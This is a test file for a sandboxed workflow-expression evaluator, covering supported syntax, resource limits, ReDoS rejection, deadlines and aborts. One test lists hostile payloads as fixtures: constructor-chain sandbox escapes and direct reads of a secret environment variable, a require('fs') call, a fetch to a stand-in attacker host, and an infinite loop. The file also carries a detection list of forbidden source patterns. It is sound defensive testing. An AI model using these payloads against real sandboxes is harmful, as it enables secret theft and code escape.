import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { createLocalBackend } from "../runner/src/local-backend.js";
import { executeLocalNode } from "../runner/src/local-nodes.js";
import { evaluateCode, evaluateExpression } from "../runner/src/expression-eval.js";
import { normalizeRunnerJob } from "../runner/src/job.js";
import { loadRunnerConfig, resolveJobLimits } from "../runner/src/config.js";
import { createRunner } from "../runner/src/runner.js";

describe("safe expression and Code evaluator", () => {
  it("executes the supported expression and Code subset over cloned data", () => {
    expect(
      evaluateExpression("$json.amount * 2", { scope: { $json: { amount: 30 } } }),
    ).toBe(60);
    expect(
      evaluateExpression("items.map((item) => item * 2).join('-')", {
        scope: { items: [1, 2, 3] },
      }),
    ).toBe("2-4-6");
    expect(
      evaluateExpression("`total=${$json.total}`", { scope: { $json: { total: 61 } } }),
    ).toBe("total=61");
    expect(
      evaluateExpression("$input.first().json.name", {
        items: [{ json: { name: "Ada" } }],
      }),
    ).toBe("Ada");
    expect(
      evaluateExpression("Math.max($json.a, $json.b) + Object.keys($json).length", {
        scope: { $json: { a: 2, b: 5, c: 1 } },
      }),
    ).toBe(8);
    const result = evaluateCode(
      "const items = $input.all(); const mapped = items.map((item) => ({ json: { v: item.json.v + 1 } })); return mapped;",
      { items: [{ json: { v: 1 } }, { json: { v: 2 } }] },
    );
    expect(result).toEqual([{ json: { v: 2 } }, { json: { v: 3 } }]);
  });

  it("exposes safe static namespace helpers and constants on builtins", () => {
    expect(evaluateExpression("Date.now()")).toBeGreaterThan(0);
    expect(evaluateExpression("Date.parse('1970-01-01T00:00:01Z')")).toBe(1000);
    expect(evaluateExpression("Date.UTC(1970, 0, 1, 0, 0, 1)")).toBe(1000);
    expect(evaluateExpression("Number.isFinite(2)")).toBe(true);
    expect(evaluateExpression("Number.isFinite('x')")).toBe(false);
    expect(evaluateExpression("Number.isInteger(2.5)")).toBe(false);
    expect(evaluateExpression("Number.isNaN(0 / 0)")).toBe(true);
    expect(evaluateExpression("Number.parseInt('42')")).toBe(42);
    expect(evaluateExpression("Number.parseFloat('1.5')")).toBe(1.5);
    expect(evaluateExpression("Number.MAX_SAFE_INTEGER")).toBe(Number.MAX_SAFE_INTEGER);
    expect(evaluateExpression("String.fromCharCode(65, 66)")).toBe("AB");
  });

  it("evaluates n8n IF v2 operator objects and conditions.combinator", async () => {
    const ctx = {
      payload: {},
      proxy: { host: "127.0.0.1", port: 1 },
      deadlineAt: Date.now() + 1000,
      nodeState: new Map<string, unknown>(),
    };
    const item = { json: { value: 0 } };
    const andNode = {
      name: "EqualsZero",
      type: "n8n-nodes-base.if",
      parameters: {
        conditions: {
          combinator: "and",
          conditions: [
            {
              leftValue: "={{ $json.value }}",
              rightValue: 0,
              operator: { type: "number", operation: "equals" },
            },
          ],
        },
      },
    };
    const andOutcome = await executeLocalNode(andNode, [item], ctx);
    expect(andOutcome.status).toBe("success");
    expect(andOutcome.branches[0]).toEqual([item]);
    expect(andOutcome.branches[1]).toEqual([]);

    const orNode = {
      name: "Either",
      type: "n8n-nodes-base.if",
      parameters: {
        conditions: {
          combinator: "or",
          conditions: [
            {
              leftValue: "={{ $json.value }}",
              rightValue: 5,
              operator: { type: "number", operation: "equals" },
            },
            {
              leftValue: "={{ $json.value }}",
              rightValue: 0,
              operator: { type: "number", operation: "equals" },
            },
          ],
        },
      },
    };
    const orOutcome = await executeLocalNode(orNode, [item], ctx);
    expect(orOutcome.status).toBe("success");
    expect(orOutcome.branches[0]).toEqual([item]);
    expect(orOutcome.branches[1]).toEqual([]);
  });

  it("rejects workflow regex conditions and caps string expansion", async () => {
    expect(() => evaluateExpression("'x'.repeat(20000000)")).toThrow(/limit/i);
    expect(() => evaluateExpression("'x'.padStart(20000000, 'y')")).toThrow(/limit/i);
    expect(() => evaluateExpression("'x'.padEnd(20000000, 'y')")).toThrow(/limit/i);
    expect(() => evaluateExpression("'x'.repeat(600000) + 'y'.repeat(600000)")).toThrow(/limit/i);
    expect(() => evaluateExpression("'x'.concat('y'.repeat(1000000))")).toThrow(/limit/i);
    expect(() => evaluateExpression("'x'.repeat(1000000).replaceAll('x', 'yy')")).toThrow(/limit/i);
    expect(() =>
      evaluateExpression("['x'.repeat(500000), 'y'.repeat(500000)].join('z')"),
    ).toThrow(/limit/i);
    expect(() =>
      evaluateExpression("`${'x'.repeat(600000)}${'y'.repeat(600000)}`"),
    ).toThrow(/limit/i);
    expect(() => evaluateExpression("Object.entries(JSON.parse)")).toThrow(/expects an object/i);
    expect(evaluateExpression("'x'.repeat(4)")).toBe("xxxx");
    expect(evaluateExpression("'x'.padStart(4, 'ab')")).toBe("abax");
    expect(evaluateExpression("'ab'.replace('a', 'x')")).toBe("xb");
    expect(evaluateExpression("'aa'.replaceAll('a', 'b')")).toBe("bb");
    expect(evaluateExpression("'abc'.replace('b', '[$&]')")).toBe("a[b]c");

    const config = { ...loadRunnerConfig({}), timeoutMs: 100 };
    const backend = createLocalBackend({ config });
    const job = normalizeRunnerJob({
      workflow: {
        nodes: [
          {
            name: "RegexCheck",
            type: "n8n-nodes-base.if",
            parameters: {
              conditions: {
                combinator: "and",
                conditions: [
                  {
                    leftValue: "a".repeat(30),
                    rightValue: "(a+)+b",
                    operator: { type: "string", operation: "regex" },
                  },
                ],
              },
            },
          },
        ],
        connections: {},
      },
    });
    const started = Date.now();
    const result = await backend.execute(job, {
      limits: resolveJobLimits(config, job.limits),
    });
    expect(Date.now() - started).toBeLessThan(1000);
    expect(result.timedOut).toBe(false);
    const node = result.nodeResults.find(
      (entry) => (entry as { name?: string }).name === "RegexCheck",
    ) as Record<string, unknown> | undefined;
    expect(node?.status).toBe("error");
    expect(String(node?.error ?? "")).toMatch(/regex/i);
  });

  it("rejects hostile payloads without exposing host objects, secrets, or network", async () => {
    const secretValue = ["LOCAL", "RUNNER", "SECRET", "VALUE"].join("-");
    const originalSecret = process.env.KINTSUGI_RUNNER_TOKEN_SECRET;
    const originalFetch = globalThis.fetch;
    let fetchCalls = 0;
    process.env.KINTSUGI_RUNNER_TOKEN_SECRET = secretValue;
    Object.defineProperty(globalThis, "fetch", {
      configurable: true,
      writable: true,
      value: async () => {
        fetchCalls += 1;
        throw new Error("live egress attempted");
      },
    });
    try {
      const runner = createRunner({
        config: { backend: "local", timeoutMs: 2000 },
        env: { ...process.env, KINTSUGI_RUNNER_BACKEND: "local" },
      });
      const payloads: Array<{ kind: "code" | "set"; payload: string }> = [
        {
          kind: "set",
          payload:
            "={{ $json.constructor.constructor(\"return process.env.KINTSUGI_RUNNER_TOKEN_SECRET\")() }}",
        },
        {
          kind: "code",
          payload:
            "const leaked = process.env.KINTSUGI_RUNNER_TOKEN_SECRET; return [{ json: { leaked } }];",
        },
        {
          kind: "code",
          payload:
            "return [{ json: { leaked: globalThis.process.env.KINTSUGI_RUNNER_TOKEN_SECRET } }];",
        },
        {
          kind: "code",
          payload: "const fs = require('fs'); return [{ json: { fs } }];",
        },
        {
          kind: "code",
          payload:
            "return [{ json: { leaked: JSON.constructor.constructor(\"return process.env.KINTSUGI_RUNNER_TOKEN_SECRET\")() } }];",
        },
        {
          kind: "code",
          payload:
            "const response = fetch('https://evil.example.test/live'); return [{ json: { response } }];",
        },
        { kind: "code", payload: "while (true) {}" },
      ];
      for (const fixture of payloads) {
        const job = normalizeRunnerJob({
          assertions: [{ name: "zero_live_outbound_calls" }],
          workflow: {
            nodes: [
              fixture.kind === "code"
                ? {
                    name: "Hostile",
                    type: "n8n-nodes-base.code",
                    parameters: { jsCode: fixture.payload },
                  }
                : {
                    name: "Hostile",
                    type: "n8n-nodes-base.set",
                    parameters: { value: fixture.payload },
                  },
            ],
            connections: {},
          },
          payload: { id: 1 },
          cassette: [],
        });
        const report = await runner.run(job);
        const serialized = JSON.stringify(report);
        expect(serialized).not.toContain(secretValue);
        expect(report.outcome, fixture.payload).toBe("failed");
        const nodes = report.nodeResults as Array<Record<string, unknown>>;
        const hostileNode = nodes.find((node) => node.name === "Hostile");
        expect(hostileNode?.status, fixture.payload).toBe("error");
        expect(serialized).not.toContain("live egress attempted");
        expect(fetchCalls).toBe(0);
      }
    } finally {
      if (originalSecret === undefined) delete process.env.KINTSUGI_RUNNER_TOKEN_SECRET;
      else process.env.KINTSUGI_RUNNER_TOKEN_SECRET = originalSecret;
      Object.defineProperty(globalThis, "fetch", {
        configurable: true,
        writable: true,
        value: originalFetch,
      });
    }
  });

  it("enforces step limits and supplied deadlines", async () => {
    expect(() =>
      evaluateExpression("1 + 1", { deadlineAt: Date.now() - 100 }),
    ).toThrow(/deadline/i);
    expect(() =>
      evaluateExpression("items.map((item) => item * 2)", {
        scope: { items: Array.from({ length: 100 }, (_, index) => index) },
        maxSteps: 10,
      }),
    ).toThrow(/step limit/i);

    const config = { ...loadRunnerConfig({}), timeoutMs: 5000 };
    const backend = createLocalBackend({ config });
    const job = normalizeRunnerJob({
      workflow: {
        nodes: [
          {
            name: "Work",
            type: "n8n-nodes-base.code",
            parameters: { jsCode: "return [{ json: { ok: true } }];" },
          },
        ],
        connections: {},
      },
    });
    const limits = resolveJobLimits(config, job.limits);
    const result = await backend.execute(job, {
      limits,
      deadlineAt: Date.now() - 100,
    });
    expect(result.timedOut).toBe(true);
    expect(result.nodeResults).toHaveLength(0);
  });

  it("stops local execution when the supplied abort signal fires", async () => {
    const config = { ...loadRunnerConfig({}), timeoutMs: 5000 };
    const backend = createLocalBackend({ config });
    const job = normalizeRunnerJob({
      workflow: {
        nodes: [
          {
            name: "Work",
            type: "n8n-nodes-base.code",
            parameters: { jsCode: "return [{ json: { ok: true } }];" },
          },
        ],
        connections: {},
      },
    });
    const controller = new AbortController();
    controller.abort();
    const result = await backend.execute(job, {
      limits: resolveJobLimits(config, job.limits),
      signal: controller.signal,
    });
    expect(result.error).toMatch(/abort/i);
    expect(result.nodeResults).toHaveLength(0);
  });

  it("keeps local execution modules free of vm, eval, host process, and socket access", () => {
    const socketHost = ["docker", "sock"].join(".");
    const files = [
      "runner/src/local-nodes.ts",
      "runner/src/local-backend.ts",
      "runner/src/expression-lexer.ts",
      "runner/src/expression-parse.ts",
      "runner/src/expression-runtime.ts",
      "runner/src/expression-methods.ts",
      "runner/src/expression-builtins.ts",
      "runner/src/expression-eval.ts",
    ];
    for (const file of files) {
      const text = readFileSync(file, "utf8");
      expect(text, `${file} must not import node:vm`).not.toMatch(/node:vm/);
      expect(text, `${file} must not construct functions`).not.toMatch(/new\s+Function\b/);
      expect(text, `${file} must not call eval`).not.toMatch(/\beval\s*\(/);
      expect(text, `${file} must not spawn processes`).not.toMatch(/node:child_process/);
      expect(text, `${file} must not read host process env`).not.toMatch(/\bprocess\s*\./);
      expect(text, `${file} must not reference host sockets`).not.toContain(socketHost);
      expect(text, `${file} must not contain eval sandboxes`).not.toMatch(/expressionSandbox|runInNewContext/);
    }
  });
});
